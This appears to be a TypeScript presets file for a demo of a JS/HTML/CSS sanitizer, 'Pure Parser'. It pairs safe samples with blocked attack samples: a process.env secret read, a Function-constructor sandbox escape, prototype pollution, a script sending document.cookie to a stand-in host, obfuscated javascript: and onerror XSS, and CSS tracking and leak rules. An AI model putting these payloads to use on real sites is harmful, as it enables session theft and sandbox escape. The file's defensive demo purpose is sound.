export interface FnPreset {
  id: string;
  label: string;
  description: string;
  kind: "safe" | "attack";
  code: string;
  args: string;
}

export interface HtmlPreset {
  id: string;
  label: string;
  description: string;
  kind: "safe" | "attack";
  html: string;
  allowLinks?: boolean;
  allowClasses?: string;
}

export interface CssPreset {
  id: string;
  label: string;
  description: string;
  kind: "safe" | "attack";
  css: string;
  scope?: string;
}

export interface UiPreset {
  id: string;
  label: string;
  description: string;
  kind: "safe" | "attack";
  html: string;
  css: string;
  fn: string;
  args: string;
  allowClasses: string;
  scope: string;
}

export const FN_PRESETS: FnPreset[] = [
  {
    id: "quick-discount",
    label: "Simple discount",
    description:
      "A friendly one-liner. Change the price or discount below and watch the answer update right away.",
    kind: "safe",
    code: `// Simple pricing formula — safe to run without eval
(price, discount = 0.2) => ({
  original: price,
  saved: Math.round(price * discount),
  finalPrice: Math.round(price * (1 - discount)),
})`,
    args: `[120, 0.25]`,
  },
  {
    id: "order-total",
    label: "Cart total",
    description:
      "Filters out inactive items and totals the rest using everyday helpers like filter, reduce, ?., and ??.",
    kind: "safe",
    code: `// Sum active items safely with ?., ??, and array helpers
(order = { items: [] }) => {
  const active = (order?.items ?? []).filter((item) => item.active);
  const subtotal = active.reduce((sum, item) => sum + item.price, 0);
  return {
    count: active.length,
    subtotal,
    total: Math.round(subtotal * (1 - (order.discount ?? 0))),
  };
}`,
    args: `[
  {
    "discount": 0.15,
    "items": [
      { "name": "Pro plan", "price": 49, "active": true },
      { "name": "Old add-on", "price": 19, "active": false },
      { "name": "Extra seats", "price": 75, "active": true }
    ]
  }
]`,
  },
  {
    id: "defaults-rest",
    label: "Stats helper",
    description:
      "Uses default values and rest arguments to turn a list of numbers into a quick summary.",
    kind: "safe",
    code: `(label = "Summary", ...values) => ({
  label: label.trim().toUpperCase(),
  min: Math.min(...values),
  max: Math.max(...values),
  sorted: values.toSorted((a, b) => a - b)
})`,
    args: `["  weekly scores ", 42, 7, 19, 3, 28]`,
  },
  {
    id: "attack-env",
    label: "Try reading secrets",
    description:
      "This snippet tries to peek at process.env. Pure Parser spots it and stops it before anything runs.",
    kind: "attack",
    code: `// Tries to read server environment variables
() => process.env.SECRET_TOKEN`,
    args: `[]`,
  },
  {
    id: "attack-rce",
    label: "Try sneaking out via Math",
    description:
      "A clever trick that shadows Math to grab the Function constructor. Blocked before a single line executes.",
    kind: "attack",
    code: `// Tries to escape by shadowing Math and reaching Function
() => {
  const Math = {
    fn: Object.getOwnPropertyDescriptor(
      Object.getPrototypeOf(() => 1),
      "constructor"
    ).value
  };
  const p = Math.fn("return globalThis.process.env.USER");
  return JSON.stringify({ toJSON: p });
}`,
    args: `[]`,
  },
  {
    id: "attack-proto",
    label: "Try mutating Object",
    description:
      "Attempts to pollute shared prototypes for the rest of your app. Stopped right at parse time.",
    kind: "attack",
    code: `// Tries to modify Object.prototype
() => Object.assign(Object.getPrototypeOf({}), { pwned: true })`,
    args: `[]`,
  },
  {
    id: "attack-random",
    label: "Try Math.random()",
    description:
      "Blocked by default so functions stay predictable. Toggle 'Allow Math.random()' below to opt in.",
    kind: "attack",
    code: `// Blocked by default so outputs stay predictable
() => Math.random()`,
    args: `[]`,
  },
  {
    id: "attack-loop",
    label: "Try an infinite loop",
    description:
      "A while(true) loop would freeze your tab with eval(). Here it is rejected before it ever runs.",
    kind: "attack",
    code: `(x) => { while (true) {} return x; }`,
    args: `[1]`,
  },
];

export const HTML_PRESETS: HtmlPreset[] = [
  {
    id: "xss-mix",
    label: "Card with sneaky scripts",
    description:
      "Real formatting stays intact and renders cleanly, while scripts, click handlers, and sketchy links vanish.",
    kind: "attack",
    html: `<div class="card fixed inset-0 z-50">
  <h2 onclick="alert(1)">Quarterly Update</h2>
  <p>Revenue grew <strong>24%</strong> this year.</p>
  <script>fetch("https://untrusted.example?c=" + document.cookie)</script>
  <a href="javascript:alert(1)">Sneaky JS link</a>
  <a href="//untrusted.example/login">Protocol-relative link</a>
  <a href="https://example.com" target="_blank">Safe HTTPS link</a>
</div>`,
    allowLinks: true,
    allowClasses: "card",
  },
  {
    id: "benign-norm",
    label: "Everyday formatting",
    description:
      "Normal HTML like uppercase tags, ampersands, and <br/> passes cleanly — even with strict mode turned on.",
    kind: "safe",
    html: `<DIV>
  <p>Profit & loss: A & B</p>
  <br/>
  <p>A clean paragraph with <strong>bold text</strong> and a list:</p>
  <ul><li>Item one</li><li>Item two</li></ul>
</DIV>`,
    allowLinks: true,
    allowClasses: "",
  },
  {
    id: "entity-obf",
    label: "Disguised attacks",
    description:
      "Hides javascript: behind HTML entities and sneaks scripts into <img> and <svg>. All three get caught.",
    kind: "attack",
    html: `<p><a href="&#106;avascript:alert(1)">Disguised JS link</a></p>
<img src="x" onerror="alert(1)">
<svg onload="alert(1)"><circle r="10"/></svg>`,
    allowLinks: true,
    allowClasses: "",
  },
];

export const CSS_PRESETS: CssPreset[] = [
  {
    id: "attack-kitchen-sink",
    label: "Style trying to break out",
    description:
      "Keeps the safe card look, scopes every rule to .pp-card, and drops trackers, overlays, and CSS tricks.",
    kind: "attack",
    css: `@import url("https://untrusted.example/track.css");
@font-face { font-family: tracker; src: url("https://untrusted.example/f.woff2"); }
body { background: red; }
input[value^="s"] { background: url("https://untrusted.example/leak?s"); }

.card {
  padding: 20px;
  border-radius: 12px;
  border: 1px solid rgba(99, 102, 241, 0.35);
  background: linear-gradient(135deg, #312e81, #1e293b);
  color: #f8fafc;
  font-weight: 600 !important;
  position: fixed;
  inset: 0;
  z-index: 99999;
  pointer-events: none;
  width: expression(alert(1));
}
.card .muted {
  color: \\72 gb(148, 163, 184);
  font-size: 14px;
}`,
    scope: ".pp-card",
  },
  {
    id: "safe-card",
    label: "Clean card theme",
    description:
      "Modern colors, spacing, and typography pass right through — safely scoped inside your container.",
    kind: "safe",
    css: `.badge {
  display: inline-block;
  padding: 4px 10px;
  border-radius: 999px;
  background: rgba(99, 102, 241, 0.16);
  color: #6366f1;
  font-size: 12px;
  font-weight: 600;
}
.title {
  margin: 12px 0 6px;
  font-size: 20px;
  font-weight: 700;
}
.body {
  margin: 0;
  opacity: 0.8;
  line-height: 1.6;
}`,
    scope: ".pp-card",
  },
];

export const UI_PRESETS: UiPreset[] = [
  {
    id: "ui-welcome",
    label: "Welcome card",
    description:
      "A safe mini-widget combining HTML, scoped CSS, and a tiny JS helper. Notice how {{name}} and {{score}} fill in.",
    kind: "safe",
    html: `<div class="card">
  <span class="badge">Member snapshot</span>
  <h3 class="title">Welcome back, {{name}}</h3>
  <p class="body">You have <strong>{{score}} points</strong> this week.</p>
</div>`,
    css: `.card {
  padding: 20px;
  border-radius: 14px;
  border: 1px solid rgba(99, 102, 241, 0.35);
  background: linear-gradient(135deg, #1e1b4b, #0f172a);
  color: #f8fafc;
}
.badge {
  display: inline-block;
  padding: 3px 10px;
  border-radius: 999px;
  background: rgba(129, 140, 248, 0.24);
  color: #c7d2fe;
  font-size: 12px;
  font-weight: 600;
}
.title { margin: 12px 0 6px; font-size: 20px; font-weight: 700; }
.body { margin: 0; color: #cbd5e1; }`,
    fn: `(data) => ({
  name: (data?.user ?? "Guest").trim(),
  score: (data?.points ?? []).reduce((a, b) => a + b, 0)
})`,
    args: `[{ "user": "  Jordan  ", "points": [30, 45, 25] }]`,
    allowClasses: "card, badge, title, body",
    scope: ".pp-demo",
  },
  {
    id: "ui-attack",
    label: "Widget with hidden attacks",
    description:
      "One shared class list and scope clean up the HTML and CSS while the safe JS math still computes your data.",
    kind: "attack",
    html: `<div class="card overlay">
  <span class="badge">Live widget</span>
  <h3 class="title" onclick="alert(1)">Hello, {{name}}</h3>
  <p class="body">Total points: <strong>{{score}}</strong></p>
  <script>alert("blocked")</script>
</div>`,
    css: `@import url("https://untrusted.example/x.css");
.card {
  padding: 20px;
  border-radius: 14px;
  border: 1px solid rgba(129, 140, 248, 0.35);
  background: linear-gradient(135deg, #111827, #1e1b4b);
  color: #f8fafc;
  position: fixed;
  z-index: 9999;
}
.badge {
  display: inline-block;
  padding: 3px 10px;
  border-radius: 999px;
  background: rgba(129, 140, 248, 0.22);
  color: #c7d2fe;
  font-size: 12px;
  font-weight: 600;
}
.title { margin: 12px 0 6px; font-size: 20px; font-weight: 700; }
.body { margin: 0; color: #cbd5e1; }
.overlay { color: red; }`,
    fn: `(data) => ({
  name: (data?.user ?? "Guest").trim(),
  score: (data?.points ?? []).reduce((a, b) => a + b, 0)
})`,
    args: `[{ "user": "  Maya  ", "points": [15, 35, 50] }]`,
    allowClasses: "card, badge, title, body",
    scope: ".pp-demo",
  },
];
